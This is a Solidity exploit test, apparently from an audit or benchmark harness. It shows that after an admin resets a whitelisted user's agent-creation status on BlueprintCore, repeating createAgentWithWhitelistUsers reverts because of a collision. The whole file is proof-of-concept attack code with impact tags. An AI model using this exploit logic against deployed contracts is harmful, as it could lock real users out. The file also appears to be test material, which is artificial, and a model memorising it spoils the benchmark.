// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../src/BlueprintCore.sol";

contract Exploit_534_L07_r1 is ExhibitHarness {
    MockERC721 nft;
    address whitelisted;
    uint256 constant TOKEN_ID = 1;
    bytes32 constant PROJECT_ID = bytes32(uint256(0x1234));
    string constant PROPOSAL = "base64Proposal";
    string constant SERVER_URL = "https://example.com";

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        whitelisted = address(0xBEEF);
        nft.mint(whitelisted, TOKEN_ID);
        blueprint.addWhitelistAddress(whitelisted);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_specific_timing", 1);
        _setup();
        _attacker(whitelisted);

        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.createAgentWithWhitelistUsers.selector,
            PROJECT_ID, PROPOSAL, address(0), SERVER_URL, TOKEN_ID
        );

        vm.prank(whitelisted);
        (bool okBefore, ) = _probe("whitelistAgentDup", address(blueprint), data);
        assertTrue(okBefore, "first call should succeed");

        blueprint.resetAgentCreationStatus(whitelisted, TOKEN_ID);

        vm.prank(whitelisted);
        (bool okAfter, ) = _probe("whitelistAgentDup", address(blueprint), data);
        assertFalse(okAfter, "second call should revert due to collision");
    }
}
